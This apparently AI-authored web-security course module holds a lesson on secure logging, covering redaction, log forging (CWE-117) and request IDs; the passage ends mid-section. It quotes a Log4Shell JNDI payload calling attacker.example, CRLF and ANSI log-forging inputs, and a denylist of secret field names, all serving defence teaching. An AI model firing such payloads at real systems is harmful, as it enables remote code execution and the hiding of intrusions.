/**
 * web-security — Chapter 9 — Logging, monitoring and incident response / Chương 9 — Log, giám sát và xử lý sự cố
 * Soạn: Gemini 4 Neon (Antigravity) theo scratchpad agy-a-web-security/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200)
 * · soát kiến thức Claude Sonnet 5.5. Ghép bằng ghep.mjs 2026-12-05T20:48. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Chapter 9 — Logging, monitoring and incident response|||Chương 9 — Log, giám sát và xử lý sự cố",
  description: "Phát hiện và phản ứng khi bị tấn công.",
  lessons: [
    {
      title: "9.1 — Security logging without leaking data|||9.1 — Ghi log bảo mật mà không làm lộ dữ liệu",
      slug: "sec-9-1-log",
      type: "LESSON",
      isFreePreview: true,
      description: "Thiết kế log bảo mật dạng JSON có cấu trúc: biết rõ sự kiện nào cần ghi, che tự động mật khẩu/token/cookie/query string, chống chèn giả dòng log (CWE-117), và gắn Request ID xuyên suốt bằng AsyncLocalStorage hoặc Spring MDC.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 9 · Lesson 9.1 · Logging, monitoring &amp; incident response</span>
<h2>Log enough to catch an attacker, never enough to become the breach</h2>
<p class="lead">Across Chapters 1 through 8 you learned how to block injection, XSS, broken access control, weak sessions, SSRF, secret leaks, and malicious packages. Even with strong prevention, bugs still ship and attackers still probe your server every single day. Chapter 9 starts with <strong>A09:2025 Security Logging and Alerting Failures</strong> (formerly <strong>A09:2021 Security Logging and Monitoring Failures</strong>): how to record structured security evidence that lets you reconstruct an attack in minutes — <em>without</em> leaking passwords, tokens, cookies, or personal data into your own log files, and without letting untrusted input forge fake log lines. By the end of this lesson, you will run four local Node.js labs on <code>127.0.0.1</code> to compare leaky vs. deeply redacted logs, exploit and fix Log Injection (<code>CWE-117</code>), correlate concurrent requests with <code>AsyncLocalStorage</code> and <code>X-Request-Id</code>, run an automated leak scanner, and apply the equivalent pattern in Spring Boot.</p>

<h3>1. Why logging sits on a razor edge — and what OWASP A09:2025 means</h3>
<p>Think of security logging like <strong>the CCTV camera and visitor sign-in desk at a bank vault</strong>. The guard must record <em>who</em> walked in, <em>when</em> they arrived, <em>which vault door</em> they tried to open, and whether the badge swipe succeeded or failed. What the camera must <strong>never</strong> do is zoom in on every customer's ATM PIN pad and print those PINs onto a notebook sitting on the front desk. Log too little, and when a burglary happens you have zero clues. Log the wrong things, and your own security log becomes a treasure chest for anyone who gets read access to the server, Docker logs, or your monitoring dashboard.</p>
<p>This failure shows up constantly in student team projects (like SWP391), during OJT internships, and on solo VPS deployments. At 1 a.m. when login fails, a developer adds <code>console.log('LOGIN BODY:', req.body, req.headers)</code> to see what the frontend sent, fixes the bug, and commits the file without removing the debug line. Weeks later, every user's plaintext password, <code>Authorization: Bearer …</code> JWT, and session cookie is sitting in plain text inside Docker stdout logs, backup archives, or a shared log viewer.</p>
<p><strong>What if you solve that by turning off all logging on authentication and sensitive routes?</strong> You fall straight into <strong>A09:2025 Security Logging and Alerting Failures</strong>. When a vulnerability is discovered months later — or when a user emails support saying their account was taken over — you cannot tell when the attack started, which accounts were touched, or whether the attacker is still inside. Prevention buys you time; <em>visibility</em> tells you whether prevention held.</p>

<div class="note-ct"><strong>Lesson from real student production incidents:</strong> In a real student web project running in production, a code review uncovered a pre-account hijacking bug in OAuth account merging (unverified email+password accounts kept the attacker's old password when the real email owner later signed in via OAuth). Because security logging had not been checked or structured for that flow, the incident report had to record honestly: <em>"no sign of exploitation observed (logs not yet checked)."</em> In the same project, fixing two other security issues produced exact security-relevant outcomes that deserve structured audit logs: rejecting unauthorised upload completion with <code>403 KEY_NOT_OWNED</code>, and rejecting stale JWTs after a password change with <code>401 SESSION_REVOKED</code>. Notice the pattern: you only know whether a newly found bug was ever abused if your app already logged those security decisions cleanly before the bug was discovered.</div>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · Edge &amp; Request ID</span><span class="lz-v">Nginx generates <code>$request_id</code> and overwrites <code>X-Request-Id</code> (or the app generates a UUID when not behind a trusted proxy), capturing real client IP and clean route path.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · Security Events</span><span class="lz-v">Auth, access-control, upload, and admin handlers emit named events (e.g. <code>auth.login.failed</code>, <code>storage.complete.denied</code>) with who/what/outcome.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · Redaction &amp; JSON</span><span class="lz-v">One shared logger module masks secrets, strips control characters (<code>&#92;r&#92;n</code>, ANSI escapes), and serialises each event as a single-line JSON object.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · Shipping &amp; Alerts</span><span class="lz-v">Logs flow from <code>stdout</code> to an external append-only log store where anomaly rules trigger alerts (covered in <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a>).</span></div>
</div>

<h3>2. What to log — and what you must NEVER log</h3>
<p>Before writing a single logger line, separate three different log families so you do not mix noisy debug dumps with forensic evidence:</p>
<ul>
  <li><strong>Access logs</strong> (usually at Nginx or HTTP middleware): every HTTP request's method, clean path, status code, response latency, client IP, and <code>requestId</code>.</li>
  <li><strong>Application / error logs</strong>: unexpected crashes, database timeouts, upstream 5xx errors — enough technical context to fix bugs without leaking secrets or raw stack traces to users.</li>
  <li><strong>Security audit logs</strong>: deliberate, structured records of security-relevant decisions (logins, password changes, MFA failures, permission denials, role escalations, account deletions, file ownership violations).</li>
</ul>
<p>Always emit security logs as <strong>structured JSON (NDJSON — Newline-Delimited JSON)</strong>: one valid JSON object per physical line. Free-form text like <code>User cuong failed login from 1.2.3.4</code> breaks as soon as a username contains a space or newline, and forces brittle regular expressions when you try to count 401/403 spikes in <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a>. Every event should carry a consistent schema: <code>ts</code> (UTC ISO-8601), <code>level</code>, <code>event</code> (stable dot-notation name like <code>auth.login.failed</code>), <code>outcome</code> (<code>success</code> / <code>failure</code> / <code>denied</code> / <code>error</code>), <code>requestId</code>, <code>actorId</code>, <code>clientIp</code>, <code>method</code>, <code>path</code>, and <code>reason</code>.</p>
<p><strong>Set log levels deliberately — never leave <code>debug</code> on in production:</strong> Use <code>error</code> for crashes and upstream failures, <code>warn</code> for security anomalies and denied actions (<code>auth.login.failed</code>, <code>403 KEY_NOT_OWNED</code>, rate-limit hits), and <code>info</code> for normal lifecycle and key audit events (<code>auth.login.success</code>, <code>admin.role.changed</code>). Keep production at <code>info</code> (never <code>debug</code> or <code>trace</code>): debug mode both explodes log volume/disk costs and routinely dumps request payloads, SQL parameters, or tokens meant only for local troubleshooting.</p>

<table>
  <thead>
    <tr>
      <th>Area</th>
      <th>MUST log (safe, high-value fields)</th>
      <th>MUST NEVER log (and why)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Authentication &amp; MFA</strong></td>
      <td><code>auth.login.success</code>, <code>auth.login.failed</code>, <code>auth.mfa.failed</code>, <code>auth.password.changed</code>, <code>auth.session.revoked</code>, <code>auth.oauth.merged</code> — with <code>actorId</code> (or masked email), <code>reason</code>, <code>clientIp</code>, <code>userAgent</code> (truncated), <code>requestId</code>.</td>
      <td>Plaintext passwords, password hashes, MFA TOTP secrets, one-time OTP codes, password-reset tokens, magic-link URLs. If an attacker reads the log, they take over accounts directly.</td>
    </tr>
    <tr>
      <td><strong>Authorisation &amp; IDOR</strong></td>
      <td><code>authz.access.denied</code>, <code>storage.complete.denied</code>, <code>admin.role.changed</code> — with <code>actorId</code>, <code>targetResourceId</code>, <code>requiredRole</code>, <code>reason</code> (e.g. <code>KEY_NOT_OWNED</code>), <code>statusCode: 403</code>.</td>
      <td>Full database records belonging to the victim (e.g. dumping the other user's private document or email inside the 403 debug message).</td>
    </tr>
    <tr>
      <td><strong>HTTP Headers &amp; URLs</strong></td>
      <td>Safe path (<code>/profile</code>), allowlisted non-sensitive query params (<code>tab=security</code>), validated <code>requestId</code>, <code>content-length</code>.</td>
      <td><code>Authorization</code> header (Bearer JWT, Basic auth), <code>Cookie</code> and <code>Set-Cookie</code> headers, <code>X-Api-Key</code>, <code>X-Internal-Token</code>, or sensitive query parameters (<code>?token=</code>, <code>?api_key=</code>, <code>?code=</code>).</td>
    </tr>
    <tr>
      <td><strong>Input validation &amp; abuse</strong></td>
      <td><code>security.input.rejected</code>, <code>security.ratelimit.triggered</code>, <code>upload.type.downgraded</code> — with rule name, field name, truncated safe sample, and <code>clientIp</code>.</td>
      <td>Raw multi-megabyte request bodies (causes disk flooding DoS) or unsanitised strings with raw newlines/ANSI escape codes (causes Log Injection).</td>
    </tr>
    <tr>
      <td><strong>Payments &amp; PII</strong></td>
      <td><code>payment.transfer.created</code>, <code>payment.webhook.invalid_sig</code> — with <code>orderId</code>, <code>amountVnd</code>, <code>currency</code>, <code>actorId</code>, status code.</td>
      <td>Credit card numbers (PAN), CVV, bank PINs, national ID numbers (CCCD/SSN), private encryption keys, full home addresses or phone numbers unless legally required and access-controlled.</td>
    </tr>
    <tr>
      <td><strong>Downstream errors</strong></td>
      <td><code>err.name</code>, <code>err.code</code>, sanitised <code>err.message</code>, target hostname + pathname (without query secrets), and <code>requestId</code>.</td>
      <td>Dumping the entire raw HTTP client error object (e.g. <code>axios</code> <code>err.config.headers</code>), raw PostgreSQL connection strings (<code>postgres://user:pass@...</code>), or <code>process.env</code>.</td>
    </tr>
  </tbody>
</table>

<p><strong>Allowlist first, denylist second:</strong> Never rely solely on a denylist of sensitive field names (substring matching like <code>otp</code>, <code>token</code>, <code>key</code>). A denylist can both <em>over-redact</em> harmless fields (for example, <code>footprint</code> contains <code>otp</code>) and <em>miss</em> sensitive names that were not listed (such as <code>pin</code>, <code>ssn</code>, or <code>cccd</code>). Your primary defence must always be an explicit <strong>allowlist</strong> of safe fields to log; central denylist redaction exists strictly as a second safety net.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I did not log <code>req.body</code>, only <code>req.url</code> and <code>err</code>, so nothing secret can leak."</strong> Two classic hidden leak channels slip past that assumption every week. First, <code>req.url</code> includes the query string: if a mobile client, webhook, OAuth callback, or legacy script calls <code>/profile?api_key=sk_live_...</code> or <code>/reset?token=...</code>, logging raw <code>req.url</code> dumps that credential into both Node logs and Nginx access logs. Second, HTTP libraries like <code>axios</code> attach the full outbound request config — including <code>Authorization: Bearer ...</code> and API keys — inside the thrown <code>error</code> object. Calling <code>logger.error(err)</code> without a safe serializer leaks your backend's own master API keys! (We covered CI and Docker build-log secret leaks in <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Lesson 7.3</a>; runtime application logs need the same discipline.)</p></div>

<p><strong>Sanitise Nginx access logs too:</strong> Nginx's default <code>combined</code> access log records <code>$request</code> (which includes the full query string <code>$args</code>, e.g. <code>GET /reset?token=... HTTP/1.1</code>). Even if your Node.js app redacts URLs, Nginx will still write every query-string secret to disk unless you define a custom <code>log_format</code> using <code>$request_method</code> and <code>$uri</code> (path only, no <code>$args</code>) with <code>escape=json</code> (illustrative config snippet — not executed in this lesson):</p>
<pre><code class="language-text"><span class="tok-comment"># Illustrative nginx.conf: log $uri (without $args) instead of $request, and include $request_id</span>
log_format sec_json escape=json '{"ts":"$time_iso8601","requestId":"$request_id","ip":"$remote_addr","method":"$request_method","path":"$uri","status":$status}';
access_log /var/log/nginx/access.log sec_json;</code></pre>

<h3>3. The attacker's angle: real breaches where logs leaked secrets or got hijacked</h3>
<p>Logging bugs are not theoretical — some of the largest engineering organisations in the world have publicly disclosed them:</p>
<ul>
  <li><strong>Twitter (May 2018 — <code>CWE-532</code>, plaintext passwords in internal logs):</strong> On its official blog in May 2018, Twitter disclosed a bug in its password-hashing pipeline that wrote users' plaintext passwords into an internal log file <em>before</em> hashing completed. Although Twitter reported finding no evidence of breach or misuse, it still had to notify every user and advise changing passwords across services — showing how expensive a single unredacted log path is.</li>
  <li><strong>Facebook / Meta (March–April 2019 — <code>CWE-532</code>, hundreds of millions of passwords logged in plaintext):</strong> In March 2019 on Facebook Newsroom, Facebook disclosed that hundreds of millions of Facebook Lite and tens of millions of other Facebook user passwords — plus (revised upward in an April 2019 update from an initial estimate in the tens of thousands) millions of Instagram user passwords — had been stored in readable plaintext inside internal log files accessible to thousands of employees. Again, the root cause was not a broken password hash in the database — it was accidental logging earlier in the pipeline.</li>
  <li><strong>Log4Shell — Apache Log4j2 (<code>CVE-2021-44228</code>, December 2021, CVSS 10.0):</strong> The most famous logging vulnerability in software history. Apache Log4j2 (used across Java / Spring ecosystems) supported string interpolation lookups inside log messages. When an application logged an untrusted HTTP header such as <code>User-Agent: &#36;{jndi:ldap://attacker.example/exploit}</code>, Log4j2 evaluated the expression, contacted the attacker's LDAP server, and loaded remote code — turning a routine log line into full <strong>Remote Code Execution (RCE)</strong>.</li>
  <li><strong>Log Injection / CRLF Log Forging (<code>CWE-117</code>):</strong> Even in Node.js (which does not do JNDI lookups), concatenating raw user input into plain-text logs lets an attacker inject carriage return and line feed characters (<code>&#92;r&#92;n</code>) to fabricate fake log lines (such as a bogus <code>auth_success user=admin</code> entry), corrupt CSV/log parsers, or inject ANSI terminal escape codes (<code>&#92;x1b[...</code>) that manipulate an admin's terminal screen when they run <code>tail -f</code>.</li>
</ul>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Threat A — Sensitive data leaked into logs (CWE-532)</div><div class="lz-nsub">Attacker (or an over-privileged employee/compromised log vendor) reads plaintext passwords, JWTs, cookies, or API keys from disk, Docker stdout, or SIEM dashboards. <strong>Defence:</strong> allowlist fields + recursive redaction + automated CI leak tests.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Threat B — Log Injection &amp; Forging (CWE-117)</div><div class="lz-nsub">Attacker injects <code>&#92;r&#92;n</code> or ANSI escapes into username/headers to insert fake lines or hide tracks in plain-text logs. <strong>Defence:</strong> strip control chars + emit single-line JSON (<code>JSON.stringify</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Threat C — Active interpretation in loggers (Log4Shell class)</div><div class="lz-nsub">Logger interprets special syntax inside untrusted strings. <strong>Defence:</strong> keep logging libraries patched (Log4j2 ≥ 2.17.1 on Java 8+ / Logback), treat user input strictly as data fields, never as format templates.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Threat D — Log flooding &amp; log tampering</div><div class="lz-nsub">Attacker spams giant payloads to fill VPS disk (DoS) or deletes <code>/var/log</code> after compromise. <strong>Defence:</strong> truncate strings, cap Docker log rotation, and ship logs off-host to an append-only store.</div></div></div>
</div>

<h3>4. See it and fix it locally: leaking secrets vs. deep redaction (Demo 1)</h3>
<div class="callout warn"><strong>Ethics &amp; safety rule:</strong> Every vulnerability reproduction and log-forging test in this lesson runs strictly against our own deliberately vulnerable local server bound to <code>127.0.0.1</code> (ports <code>18591–18593</code>). Never send injection or fuzzing payloads to any system you do not own or have written permission to test.</div>
<p>Let us prove how easily a normal Express-style backend leaks <strong>six different secrets</strong> in three ordinary requests — and then build a zero-dependency structured logger with <strong>allowlisting + recursive deep redaction</strong> that catches every single one, including nested objects, query strings, and downstream client errors.</p>
<p><strong>Quick JavaScript syntax note (<code>WeakSet</code>):</strong> When you walk an object recursively to mask nested keys, a circular reference (an object pointing back to itself, common in Node.js <code>req</code> or error objects) would crash with <code>Maximum call stack size exceeded</code>. Passing <code>seen = new WeakSet()</code> remembers every object already visited (<code>seen.has(obj)</code> → return <code>'[CIRCULAR]'</code>, else <code>seen.add(obj)</code>) without leaking memory.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</span>
<span class="tok-comment">// Demo 1: Compare a naive leaky logger against a structured JSON security logger</span>
<span class="tok-comment">// with deep redaction on a local 127.0.0.1 HTTP server (no external packages).</span>
import http from 'node:http';
import crypto from 'node:crypto';

const PORT = 18591;

const SENSITIVE_KEY_PARTS = [
  'password', 'passwd', 'secret', 'token', 'authorization',
  'cookie', 'setcookie', 'apikey', 'sessionid', 'otp',
  'cvv', 'creditcard', 'privatekey',
];

function isSensitiveKey(key) {
  const norm = String(key).toLowerCase().replace(/[-_&#92;s]/g, '');
  return SENSITIVE_KEY_PARTS.some((part) =&gt; norm.includes(part));
}

function redactString(value) {
  return String(value)
    <span class="tok-comment">// Mask Bearer tokens and JWT-shaped strings</span>
    .replace(/Bearer&#92;s+[A-Za-z0-9&#92;-._~+/]+=*/gi, 'Bearer [REDACTED]')
    .replace(/&#92;beyJ[A-Za-z0-9_-]{8,}&#92;.[A-Za-z0-9_-]{8,}&#92;.[A-Za-z0-9_-]{4,}&#92;b/g, '[REDACTED_JWT]')
    <span class="tok-comment">// Mask common API key prefixes (e.g., sk_live_..., ghp_...)</span>
    .replace(/&#92;b(sk_live_|sk_test_|pk_live_|ghp_)[A-Za-z0-9_-]{6,}&#92;b/g, '$1[REDACTED]')
    <span class="tok-comment">// Mask sensitive query parameters inside URLs (exact names here; Practice #2 upgrades this for compound names like reset_token)</span>
    .replace(/([?&amp;](?:api_key|apikey|token|access_token|secret|password|sig)=)([^&amp;#&#92;s]+)/gi, '$1[REDACTED]');
}

function maskEmail(email) {
  const s = String(email || '');
  const at = s.indexOf('@');
  if (at &lt;= 0) return '[REDACTED_EMAIL]';
  return &#96;&#36;{s[0]}***&#36;{s.slice(at)}&#96;;
}

function redactDeep(value, seen = new WeakSet()) {
  if (value === null || value === undefined) return value;
  if (typeof value === 'string') return redactString(value);
  if (typeof value !== 'object') return value;
  if (seen.has(value)) return '[CIRCULAR]';
  seen.add(value);

  if (Array.isArray(value)) return value.map((item) =&gt; redactDeep(item, seen));

  const clean = {};
  for (const [k, v] of Object.entries(value)) {
    if (isSensitiveKey(k)) {
      clean[k] = '[REDACTED]';
    } else if (k.toLowerCase() === 'email' &amp;&amp; typeof v === 'string') {
      clean[k] = maskEmail(v);
    } else {
      clean[k] = redactDeep(v, seen);
    }
  }
  return clean;
}

function sanitizeUrlPath(rawUrl) {
  const parsed = new URL(rawUrl, 'http://127.0.0.1');
  const redactedParams = [];
  for (const [k, v] of parsed.searchParams.entries()) {
    redactedParams.push(&#96;&#36;{k}=&#36;{isSensitiveKey(k) ? '[REDACTED]' : redactString(v)}&#96;);
  }
  return redactedParams.length &gt; 0
    ? &#96;&#36;{parsed.pathname}?&#36;{redactedParams.join('&amp;')}&#96;
    : parsed.pathname;
}
<span class="tok-comment">// Full runnable server + 3 fetch requests in chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</span></code></pre>

<p>Run <code>node chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</code> and compare the two halves of the real output side by side:</p>
<div class="out">=== MODE: VULNERABLE ===
[VULN-LOG] POST /login headers={} body={"email":"cuong@fpt.edu.vn","password":"SuperSecretPassword!2026","mfa":{"otpCode":"482910"}}
[VULN-LOG] GET /profile?api_key=sk_live_9876543210abcdef&amp;tab=security headers={"authorization":"Bearer eyJhbGciOiJIUzI1NiJ9.dXNlcl8xMDQy.c2lnbmF0dXJlMTIz","cookie":"sid=sess_live_abc123xyz; theme=dark"} body={}
[VULN-LOG] POST /transfer headers={} body={"toAccount":"acc_2088","amountVnd":500000}
[VULN-ERR] {"message":"Payment gateway timeout","code":"ETIMEDOUT","config":{"url":"https://payments.internal/charge?api_key=sk_live_FAKE_gateway_998877","headers":{"Authorization":"Bearer eyJhbGciOiJIUzI1NiJ9.c3ViOnBheQ.c2lnMTIzNA"}}}

=== MODE: SAFE_REDACTED ===
{"ts":"2026-12-01T07:10:00.000Z","level":"warn","event":"auth.login.failed","requestId":"req_1d5a3645aab2","method":"POST","path":"/login","clientIp":"127.0.0.1","latencyMs":1,"outcome":"failure","reason":"INVALID_CREDENTIALS","actorEmailMasked":"c***@fpt.edu.vn","meta":{"receivedBodyPreview":{"email":"c***@fpt.edu.vn","password":"[REDACTED]","mfa":{"otpCode":"[REDACTED]"}}}}
{"ts":"2026-12-01T07:10:00.000Z","level":"info","event":"account.profile.read","requestId":"req_6bff2df04853","method":"GET","path":"/profile?api_key=[REDACTED]&amp;tab=security","clientIp":"127.0.0.1","latencyMs":0,"outcome":"success","actorId":"usr_1042","headersSample":{"authorization":"[REDACTED]","cookie":"[REDACTED]"}}
{"ts":"2026-12-01T07:10:00.000Z","level":"error","event":"payment.transfer.upstream_error","requestId":"req_fd487d426f89","method":"POST","path":"/transfer","clientIp":"127.0.0.1","latencyMs":0,"outcome":"error","actorId":"usr_1042","amountVnd":500000,"errCode":"ETIMEDOUT","errMessage":"Payment gateway timeout","upstreamUrl":"https://payments.internal/charge?api_key=[REDACTED]"}</div>

<p>Read those two blocks carefully. In <code>VULNERABLE</code> mode, three everyday requests leaked six secrets: a plaintext password, a nested MFA OTP code, an API key in the query string, a Bearer JWT, a live session cookie, and the payment gateway's own internal credentials inside <code>[VULN-ERR]</code>. In <code>SAFE_REDACTED</code> mode, <strong>every single secret became <code>[REDACTED]</code></strong>, the email was masked to <code>c***@fpt.edu.vn</code>, non-sensitive query param <code>tab=security</code> stayed intact for debugging, and every line is machine-parseable JSON with an explicit <code>event</code> name and <code>requestId</code>.</p>
<p><strong>Important nuance about <code>isSensitiveKey</code>:</strong> Because <code>isSensitiveKey</code> uses substring denylist matching (<code>otp</code>, <code>token</code>, <code>key</code>), it can occasionally over-redact benign keys (e.g. <code>footprint</code> matches <code>otp</code>, <code>keyboard</code> matches <code>key</code>) and still miss sensitive fields absent from the list (such as <code>pin</code>, <code>ssn</code>, or <code>cccd</code>). Treat denylist redaction strictly as a <strong>second safety net</strong>; your primary line of defence is always the allowlist described in the Golden rule below.</p>

<p>In a real Express + TypeScript backend, you do not have to hand-write a production JSON logger from scratch — libraries like <strong>Pino</strong> (<code>pino</code> + <code>pino-http</code>) have built-in, fast redaction paths using dot/wildcard notation (illustrative snippet below — not executed in this lesson; same behaviour as Demo 1 above):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Illustrative Express + Pino setup (not run here; same behaviour as Demo 1 above)</span>
import pino from 'pino';

export const logger = pino({
  level: process.env.LOG_LEVEL || 'info',
  <span class="tok-comment">// Central redaction applied to EVERY log call across the entire app</span>
  redact: {
    paths: [
      'req.headers.authorization',
      'req.headers.cookie',
      'res.headers["set-cookie"]',
      '*.password',
      '*.*.password',
      '*.token',
      '*.refreshToken',
      '*.otpCode',
      'err.config.headers.Authorization',
    ],
    censor: '[REDACTED]',
  },
  <span class="tok-comment">// Safe error serializer: never dump raw axios/http config objects</span>
  serializers: {
    err: (e) =&gt; ({ type: e.name, code: e.code, message: e.message }),
  },
});</code></pre>
<div class="callout ok"><strong>Golden rule of defence in depth:</strong> Use an <strong>allowlist</strong> first (only pass explicitly chosen safe fields into <code>logger.info(...)</code>, never pass raw <code>req.body</code> or <code>req.headers</code>), AND keep central redaction turned on as a <strong>safety net</strong> in case a teammate forgets during a late-night hotfix.</div>

<h3>5. Attack and fix locally: Log Injection / CRLF Forging (Demo 2)</h3>
<p>Imagine a building security desk with a paper visitor logbook. An intruder writes their name as <code>guest</code>, drops to the next line on the page, and writes in matching handwriting: <code>07:15 [INFO] auth_success user=admin role=SUPERADMIN</code>. Anyone glancing down the page later thinks the administrator logged in normally. That is <strong>Log Injection / CRLF Log Forging (<code>CWE-117</code>)</strong>.</p>
<p>In Demo 2, we spin up a local server on <code>127.0.0.1:18592</code> and send just <strong>two</strong> HTTP requests: one carrying embedded <code>&#92;r&#92;n</code> fake log entries inside <code>username</code>, and one carrying raw ANSI terminal escape sequences (<code>&#92;x1b[31m</code>) plus a 200-character junk string to demonstrate log flooding.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-1-log/02-log-injection-forging.mjs</span>
<span class="tok-comment">// Demo 2: Reproduce CWE-117 (Log Injection / CRLF + ANSI escape) and fix with JSON + sanitization.</span>
function sanitizeLogField(value, maxLen = 120) {
  const str = String(value ?? '')
    <span class="tok-comment">// Remove ANSI escape sequences (terminal color/cursor control)</span>
    .replace(/&#92;x1b&#92;[[0-9;]*[A-Za-z]/g, '')
    <span class="tok-comment">// Replace CR, LF, TAB, C0/DEL control chars, and Unicode line breaks (NEL U+0085, LS U+2028, PS U+2029)</span>
    .replace(/[&#92;r&#92;n&#92;t&#92;x00-&#92;x1f&#92;x7f&#92;u0085&#92;u2028&#92;u2029]/g, ' ')
    .trim();
  return str.length &gt; maxLen ? &#96;&#36;{str.slice(0, maxLen)}...[TRUNCATED]&#96; : str;
}

<span class="tok-comment">// VULNERABLE: plain-text string interpolation</span>
const vulnLine = &#96;2026-12-01T07:15:00Z [WARN] auth_failed user=&#36;{username} ip=127.0.0.1&#96;;

<span class="tok-comment">// SAFE: control characters stripped + strict single-line JSON serialization</span>
const safeLine = JSON.stringify({
  ts: '2026-12-01T07:15:00Z',
  level: 'warn',
  event: 'auth.login.failed',
  attemptedUser: sanitizeLogField(username),
  clientIp: '127.0.0.1',
  outcome: 'failure',
});</code></pre>

<p>Run <code>node chay/sec-9-1-log/02-log-injection-forging.mjs</code> and watch 2 requests turn into 4 lines in the vulnerable log, versus strictly 2 lines in the fixed JSON log:</p>
<div class="out">=== VULNERABLE (sent 2 requests -&gt; 4 lines in log file) ===
line 1: 2026-12-01T07:15:00Z [WARN] auth_failed user=guest
line 2: 2026-12-01T07:15:00Z [INFO] auth_success user=admin role=SUPERADMIN ip=10.0.0.5
line 3: 2026-12-01T07:15:01Z [WARN] audit_trail=disabled ip=127.0.0.1
line 4: 2026-12-01T07:15:00Z [WARN] auth_failed user=&lt;ESC&gt;[31mFAKE_ALERT&lt;ESC&gt;[0m_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA ip=127.0.0.1

=== SAFE_JSON (sent 2 requests -&gt; 2 lines in log file) ===
line 1: {"ts":"2026-12-01T07:15:00Z","level":"warn","event":"auth.login.failed","attemptedUser":"guest  2026-12-01T07:15:00Z [INFO] auth_success user=admin role=SUPERADMIN ip=10.0.0.5  2026-12-01T07:15:01Z [WARN] audi...[TRUNCATED]","clientIp":"127.0.0.1","outcome":"failure"}
line 2: {"ts":"2026-12-01T07:15:00Z","level":"warn","event":"auth.login.failed","attemptedUser":"FAKE_ALERT_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA...[TRUNCATED]","clientIp":"127.0.0.1","outcome":"failure"}</div>

<p>Look at <code>line 2</code> and <code>line 3</code> in <code>VULNERABLE</code> mode: the attacker successfully planted a fake <code>[INFO] auth_success user=admin role=SUPERADMIN</code> line and a fake <code>audit_trail=disabled</code> line on their own physical rows! In <code>SAFE_JSON</code> mode, two layers protect you together: <code>JSON.stringify</code> already escapes literal <code>&#92;r</code> and <code>&#92;n</code> into <code>&#92;&#92;r</code> and <code>&#92;&#92;n</code> (locking the attacker's string inside <code>"attemptedUser"</code> so the real <code>"event"</code> stays <code>"auth.login.failed"</code>), and you should <strong>still keep <code>sanitizeLogField</code></strong> for two reasons: (1) it strips ANSI escape sequences before an admin inspects logs with <code>tail -f</code> or <code>jq -r</code> in a terminal, and (2) it strips Unicode line breaks such as <code>U+0085</code> (NEL), <code>U+2028</code> (Line Separator), and <code>U+2029</code> (Paragraph Separator), which <code>JSON.stringify</code> does <em>not</em> escape yet some log viewers treat as newlines.</p>

<h3>6. Request ID &amp; Correlation ID: tracing one request across concurrent traffic (Demo 3)</h3>
<p>Think of a <strong>Request ID (also called a Correlation ID)</strong> like <strong>the tracking number printed on an e-commerce parcel</strong>. When a warehouse handles a thousand parcels simultaneously across receiving, packing, customs, and delivery, every station scans the same tracking number into its ledger. Without that number, you just see a pile of anonymous timestamps ("parcel rejected at 07:20:00", "parcel approved at 07:20:00") and cannot tell which failure belonged to which customer. With a <code>requestId</code>, one grep or SIEM filter pulls the entire chronological timeline of a single HTTP request across Nginx, Express middleware, authentication, business services, database errors, and the final HTTP status code.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1 · Edge</span><span class="lz-t">Nginx / Gateway</span><span class="lz-d">Generates <code>$request_id</code>, logs it in Nginx access logs, and <strong>overwrites</strong> <code>proxy_set_header X-Request-Id $request_id;</code> so public clients cannot spoof it.</span></div>
<div class="lz-step"><span class="lz-k">Step 2 · Validate</span><span class="lz-t">Server Entry Middleware</span><span class="lz-d">Accepts <code>X-Request-Id</code> <strong>only</strong> from a trusted proxy (validated by regex), otherwise generates a fresh <code>crypto.randomUUID()</code>. Optional frontend trace IDs travel in a separate <code>X-Client-Trace-Id</code> header.</span></div>
<div class="lz-step"><span class="lz-k">Step 3 · Context</span><span class="lz-t">AsyncLocalStorage / MDC</span><span class="lz-d">Stores <code>{ requestId, actorId }</code> in async context so deep service functions read it automatically without passing <code>req</code> everywhere.</span></div>
<div class="lz-step"><span class="lz-k">Step 4 · Correlate</span><span class="lz-t">Every Log Line</span><span class="lz-d">Auth check, ownership check (<code>KEY_NOT_OWNED</code>), DB timeout, and HTTP response all stamp the exact same <code>requestId</code>.</span></div>
